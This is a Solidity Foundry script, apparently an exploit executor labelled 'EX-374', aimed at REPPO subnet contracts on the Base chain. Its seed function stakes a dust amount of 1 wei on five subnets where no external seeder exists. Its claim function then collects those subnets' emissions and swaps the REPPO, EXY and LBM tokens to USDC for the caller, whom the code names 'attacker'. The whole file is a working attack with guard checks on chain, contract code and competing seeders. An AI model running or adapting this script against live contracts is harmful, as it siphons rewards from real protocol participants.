// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

interface Vm {
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
    function envUint(string calldata name) external view returns (uint256);
    function addr(uint256 privateKey) external view returns (address);
}
interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function allowance(address, address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}
interface IWETH is IERC20 { function deposit() external payable; }
interface IVeReppo { function currentEpoch() external view returns (uint256); function epochEnd(uint256) external view returns (uint256); }
interface IPodManagerV2 {
    function seedREPPOEmissionsExternal(uint256 subnetId, uint256 amount) external;
    function getTotalSubnetExternalREPPOContributions(uint256 epoch, uint256 subnetId) external view returns (uint256);
    function getSubnetExternalREPPOContributionOfContributor(uint256 epoch, uint256 subnetId, address contributor) external view returns (uint256);
}
interface ISubnetManager {
    function getSeedingEnabled(uint256 subnetId) external view returns (bool);
    function getSeederFeeShare(uint256 subnetId) external view returns (uint8);
    function claimReppoEarnings(uint256 subnetId, uint256 epoch) external;
    function claimPrimaryTokenEarnings(uint256 subnetId, uint256 epoch) external;
}
interface ISwapRouter02 {
    struct ExactInputSingleParams {
        address tokenIn; address tokenOut; uint24 fee; address recipient;
        uint256 amountIn; uint256 amountOutMinimum; uint160 sqrtPriceLimitX96;
    }
    function exactInputSingle(ExactInputSingleParams calldata p) external payable returns (uint256 amountOut);
}
interface IAeroRouter {
    struct Route { address from; address to; bool stable; address factory; }
    function swapExactTokensForTokens(uint256,uint256,Route[] calldata,address,uint256) external returns (uint256[] memory);
}
interface IUniV2Router {
    function swapExactTokensForTokens(uint256,uint256,address[] calldata,address,uint256) external returns (uint256[] memory);
}

/// @notice EX-374 guarded executor (Base). Preflight is read-only; seed/claim owe PRIVATE_KEY env.
contract ReppoExecute {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant VE = 0x0EFBE19Cb7B07D934D01990a8989E9CaA98b9009;
    address constant PM = 0x5C563f853eb4db33005A5C1aD9290e8560254A80;
    address constant SM = 0x2629A8083065938B533b117704935D727270eE7A;
    address constant REPPO = 0xFf8104251E7761163faC3211eF5583FB3F8583d6;
    address constant EXY = 0xA35Cd1e7e0411986FDfb1E4E0f76741DaF66b075;
    address constant LBM = 0x15B15FA54b629C634958E8BD639b2fc8af654974;
    address constant WETH = 0x4200000000000000000000000000000000000006;
    address constant USDC = 0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913;
    address constant SWAPROUTER = 0x2626664c2603336E57B271c5C0b26F421741e481;
    address constant AERO_ROUTER = 0xcF77a3Ba9A5CA399B7c97c74d54e5b1Beb874E43;
    address constant AERO_FACTORY = 0x420DD381b31aEf6683db6B902084cB0FFECe40Da;
    address constant UNIV2_ROUTER = 0x4752ba5DBc23f44D87826276BF6Fd6b1C372aD24;
    uint256[5] internal TARGET_SIDS = [uint256(13), 17, 18, 21, 22];

    function _verifyCode() internal view {
        require(block.chainid == 8453, "EX374: wrong chain id");
        require(SM.code.length == 1033 && SM.code.length != 0, "EX374: SM proxy code changed");
        require(PM.code.length == 1033, "EX374: PM proxy code changed");
        require(VE.code.length == 1033, "EX374: VE proxy code changed");
        require(REPPO.code.length == 45, "EX374: REPPO clone code changed");
        require(SWAPROUTER.code.length == 24497, "EX374: SwapRouter02 code changed");
        require(AERO_ROUTER.code.length == 23581, "EX374: Aerodrome router code changed");
        require(UNIV2_ROUTER.code.length == 17891, "EX374: UniV2 router code changed");
    }

    function preflight() external view returns (bool) {
        _verifyCode();
        return true;
    }

    /// @notice Acquire 5 wei REPPO if needed and seed current epoch on 5 earning subnets. Run before epochEnd.
    function seed() external {
        _verifyCode();
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address attacker = vm.addr(pk);
        uint256 epoch = IVeReppo(VE).currentEpoch();
        uint256 end = IVeReppo(VE).epochEnd(epoch);
        require(block.timestamp < end, "EX374: epoch already ended; do not seed");
        for (uint256 i = 0; i < 5; i++) {
            uint256 sid = TARGET_SIDS[i];
            require(ISubnetManager(SM).getSeedingEnabled(sid), "EX374: seeding disabled on subnet");
            require(IPodManagerV2(PM).getTotalSubnetExternalREPPOContributions(epoch, sid) == 0, "EX374: external seeder already present; abort dilution");
        }
        vm.startBroadcast(pk);
        if (IERC20(REPPO).balanceOf(attacker) < 5) {
            IWETH(WETH).deposit{value: 1e12}();
            IERC20(WETH).approve(SWAPROUTER, type(uint256).max);
            ISwapRouter02(SWAPROUTER).exactInputSingle(
                ISwapRouter02.ExactInputSingleParams(WETH, REPPO, 10000, attacker, 1e12, 1, 0)
            );
        }
        if (IERC20(REPPO).allowance(attacker, PM) < 5) {
            IERC20(REPPO).approve(PM, type(uint256).max);
        }
        for (uint256 i = 0; i < 5; i++) {
            IPodManagerV2(PM).seedREPPOEmissionsExternal(TARGET_SIDS[i], 1);
        }
        vm.stopBroadcast();
    }

    /// @notice Claim previous epoch earnings and sell REPPO/EXY/LBM to USDC on Base. Run after epoch rollover.
    function claim() external {
        _verifyCode();
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address attacker = vm.addr(pk);
        uint256 target = IVeReppo(VE).currentEpoch() - 1;
        require(block.timestamp >= IVeReppo(VE).epochEnd(target), "EX374: target epoch not ended");
        for (uint256 i = 0; i < 5; i++) {
            uint256 sid = TARGET_SIDS[i];
            require(IPodManagerV2(PM).getSubnetExternalREPPOContributionOfContributor(target, sid, attacker) > 0, "EX374: caller did not seed target epoch");
        }
        vm.startBroadcast(pk);
        ISubnetManager(SM).claimReppoEarnings(13, target);
        ISubnetManager(SM).claimReppoEarnings(17, target);
        ISubnetManager(SM).claimReppoEarnings(18, target);
        ISubnetManager(SM).claimPrimaryTokenEarnings(21, target);
        ISubnetManager(SM).claimPrimaryTokenEarnings(22, target);

        uint256 rbal = IERC20(REPPO).balanceOf(attacker);
        if (rbal > 0) {
            if (IERC20(REPPO).allowance(attacker, SWAPROUTER) < rbal) IERC20(REPPO).approve(SWAPROUTER, type(uint256).max);
            ISwapRouter02(SWAPROUTER).exactInputSingle(
                ISwapRouter02.ExactInputSingleParams(REPPO, USDC, 3000, attacker, rbal, 0, 0)
            );
        }
        uint256 ebal = IERC20(EXY).balanceOf(attacker);
        if (ebal > 0) {
            if (IERC20(EXY).allowance(attacker, AERO_ROUTER) < ebal) IERC20(EXY).approve(AERO_ROUTER, type(uint256).max);
            IAeroRouter.Route[] memory routes = new IAeroRouter.Route[](1);
            routes[0] = IAeroRouter.Route(EXY, WETH, false, AERO_FACTORY);
            IAeroRouter(AERO_ROUTER).swapExactTokensForTokens(ebal, 0, routes, attacker, type(uint256).max);
        }
        uint256 lbal = IERC20(LBM).balanceOf(attacker);
        if (lbal > 0) {
            if (IERC20(LBM).allowance(attacker, UNIV2_ROUTER) < lbal) IERC20(LBM).approve(UNIV2_ROUTER, type(uint256).max);
            address[] memory path = new address[](2);
            path[0] = LBM; path[1] = USDC;
            IUniV2Router(UNIV2_ROUTER).swapExactTokensForTokens(lbal, 0, path, attacker, type(uint256).max);
        }
        uint256 wbal = IERC20(WETH).balanceOf(attacker);
        if (wbal > 0) {
            if (IERC20(WETH).allowance(attacker, SWAPROUTER) < wbal) IERC20(WETH).approve(SWAPROUTER, type(uint256).max);
            ISwapRouter02(SWAPROUTER).exactInputSingle(
                ISwapRouter02.ExactInputSingleParams(WETH, USDC, 500, attacker, wbal, 0, 0)
            );
        }
        vm.stopBroadcast();
    }
}
